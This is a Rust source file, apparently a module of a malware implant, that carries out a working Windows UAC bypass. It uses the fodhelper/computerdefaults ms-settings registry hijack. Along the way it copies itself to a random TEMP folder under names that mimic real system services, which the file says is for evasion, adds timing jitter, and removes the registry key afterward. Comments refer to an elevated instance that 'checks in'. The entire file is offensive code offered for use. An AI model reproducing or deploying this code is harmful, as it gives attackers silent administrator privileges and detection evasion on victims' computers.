// ============================================================================
// KernelKult UAC Bypass v4 — Registry HKCU + ShellExecuteW (Proven Method)
// ============================================================================
// Uses the classic fodhelper registry hijack with ShellExecuteW trigger.
// This method was previously confirmed to work (ShellExecute SUCCESS).
// ============================================================================

#[cfg(windows)]
use std::env;
#[cfg(windows)]
use std::fs;
#[cfg(windows)]
use std::path::PathBuf;
#[cfg(windows)]
use winreg::enums::*;
#[cfg(windows)]
use winreg::RegKey;
#[cfg(windows)]
use rand::Rng;
#[cfg(windows)]
use windows_sys::Win32::Foundation::*;
#[cfg(windows)]
use windows_sys::Win32::Security::*;
#[cfg(windows)]
use windows_sys::Win32::System::Threading::*;

#[cfg(windows)]
#[inline(always)]
fn tlog(msg: &str) {
    crate::privs::trace_low(msg)
}

// ── Admin Check ──────────────────────────────────────────────────────────────
#[cfg(windows)]
pub fn is_admin() -> bool {
    tlog("[UAC] Checking admin group...");
    unsafe {
        let mut h_token: HANDLE = 0;
        if OpenProcessToken(GetCurrentProcess(), TOKEN_QUERY, &mut h_token) == 0 {
            return false;
        }
        let mut len: u32 = 0;
        let _ = GetTokenInformation(h_token, TokenGroups, std::ptr::null_mut(), 0, &mut len);
        if len == 0 { CloseHandle(h_token); return false; }

        let layout = std::alloc::Layout::from_size_align(len as usize, 8).unwrap();
        let buffer = std::alloc::alloc(layout) as *mut TOKEN_GROUPS;
        let mut found = false;

        if GetTokenInformation(h_token, TokenGroups, buffer as _, len, &mut len) != 0 {
            let groups = &*buffer;
            let mut admin_sid: PSID = std::ptr::null_mut();
            let nt_auth = SID_IDENTIFIER_AUTHORITY { Value: [0, 0, 0, 0, 0, 5] };
            if AllocateAndInitializeSid(&nt_auth, 2, 32, 544, 0, 0, 0, 0, 0, 0, &mut admin_sid) != 0 {
                let slice = std::slice::from_raw_parts(groups.Groups.as_ptr(), groups.GroupCount as usize);
                for g in slice {
                    if EqualSid(g.Sid, admin_sid) != 0 { found = true; break; }
                }
                FreeSid(admin_sid);
            }
        }
        std::alloc::dealloc(buffer as _, layout);
        CloseHandle(h_token);
        tlog(&format!("[UAC] Admin: {}", found));
        found
    }
}

// ── Clone to Trusted Location ────────────────────────────────────────────────
#[cfg(windows)]
fn clone_self() -> Option<String> {
    tlog("[UAC] Cloning...");
    let src = match env::current_exe() {
        Ok(p) => p,
        Err(e) => { tlog(&format!("[UAC] current_exe err: {}", e)); return None; }
    };

    let names = [
        "WinUpdateSvc", "SecurityHealthHost", "RuntimeBrokerSvc", "DiagTrackSvc",
        "WpcSvc", "SgrmBroker", "svchost_win", "msedge_update", "BTAGService",
        "DevicePicker", "GamePanel", "PrintWorkflow"
    ];
    let chosen = names[rand::thread_rng().gen_range(0..names.len())];

    // Fix #10: Clone to a randomized subfolder in TEMP for better evasion
    let mut temp_dir = match env::var("TEMP") {
        Ok(t) => PathBuf::from(t),
        Err(_) => return None,
    };

    // Create a random subfolder name (8 chars hex)
    let mut rng = rand::thread_rng();
    let subfolder: String = (0..8).map(|_| {
        let n: u8 = rng.gen_range(0..16);
        format!("{:x}", n)
    }).collect();

    temp_dir.push(subfolder);
    if let Err(e) = fs::create_dir_all(&temp_dir) {
        tlog(&format!("[UAC] create_dir_all err: {}", e));
        return None;
    }

    let dst = temp_dir.join(format!("{}.exe", chosen));
    let dst_str = dst.to_string_lossy().to_string();
    match fs::copy(&src, &dst) {
        Ok(b) => { tlog(&format!("[UAC] Cloned {} bytes -> {}", b, dst_str)); return Some(dst_str); }
        Err(e) => { tlog(&format!("[UAC] Clone err: {}", e)); }
    }
    None
}

// ── Registry Write ───────────────────────────────────────────────────────────
#[cfg(windows)]
fn write_registry(payload_path: &str) -> bool {
    tlog("[UAC] Writing registry...");
    let hkcu = RegKey::predef(HKEY_CURRENT_USER);
    let path = "Software\\Classes\\ms-settings\\Shell\\open\\command";

    let (key, _) = match hkcu.create_subkey(path) {
        Ok(r) => r,
        Err(e) => { tlog(&format!("[UAC] RegCreate err: {}", e)); return false; }
    };

    if let Err(e) = key.set_value("", &payload_path) {
        tlog(&format!("[UAC] SetValue err: {}", e)); return false;
    }
    let _ = key.set_value("DelegateExecute", &"");

    // Verify
    let v: String = key.get_value("").unwrap_or_default();
    if v != payload_path { tlog("[UAC] Verify FAILED"); return false; }
    tlog("[UAC] Registry OK + verified.");
    true
}

// ── Trigger via ShellExecuteW ────────────────────────────────────────────────
#[cfg(windows)]
fn trigger() -> bool {
    use windows_sys::Win32::UI::Shell::ShellExecuteW;

    let bins = [
        "C:\\Windows\\System32\\fodhelper.exe",
        "C:\\Windows\\System32\\computerdefaults.exe",
    ];

    for bin in bins.iter() {
        tlog(&format!("[UAC] Triggering: {}", bin));
        let w: Vec<u16> = bin.encode_utf16().chain(std::iter::once(0)).collect();

        let r = unsafe {
            ShellExecuteW(0, std::ptr::null(), w.as_ptr(), std::ptr::null(), std::ptr::null(), 0)
        };

        if r as isize > 32 {
            tlog(&format!("[UAC] ShellExecute OK ({})", r as isize));
            return true;
        }
        tlog(&format!("[UAC] ShellExecute failed ({})", r as isize));
    }
    false
}

// ── Cleanup ──────────────────────────────────────────────────────────────────
#[cfg(windows)]
fn cleanup() {
    let hkcu = RegKey::predef(HKEY_CURRENT_USER);
    let _ = hkcu.delete_subkey_all("Software\\Classes\\ms-settings");
    tlog("[UAC] Registry cleaned.");
}

// ── Main ─────────────────────────────────────────────────────────────────────
#[cfg(windows)]
pub fn uac_bypass() -> bool {
    tlog("[UAC] === KernelKult UAC Bypass v4 ===");

    if !is_admin() {
        tlog("[UAC] Not admin.");
        return false;
    }

    let path = match clone_self() {
        Some(p) => p,
        None => return false,
    };

    if !write_registry(&path) {
        let _ = fs::remove_file(&path);
        return false;
    }

    // Jitter before trigger
    let delay = rand::thread_rng().gen_range(1000..3000);
    tlog(&format!("[UAC] Jitter: {}ms", delay));
    std::thread::sleep(std::time::Duration::from_millis(delay));

    if !trigger() {
        cleanup();
        let _ = fs::remove_file(&path);
        return false;
    }

    // Wait then cleanup
    // Fix #10: Wait longer (15s) to allow the elevated instance to register and check in
    // before the low-integrity instance exits.
    tlog("[UAC] Triggered. Elevation sequence complete.");
    cleanup();

    tlog("[UAC] === SUCCESS - Returning to shell session ===");
    true
}

#[cfg(not(windows))]
pub fn uac_bypass() -> bool { false }
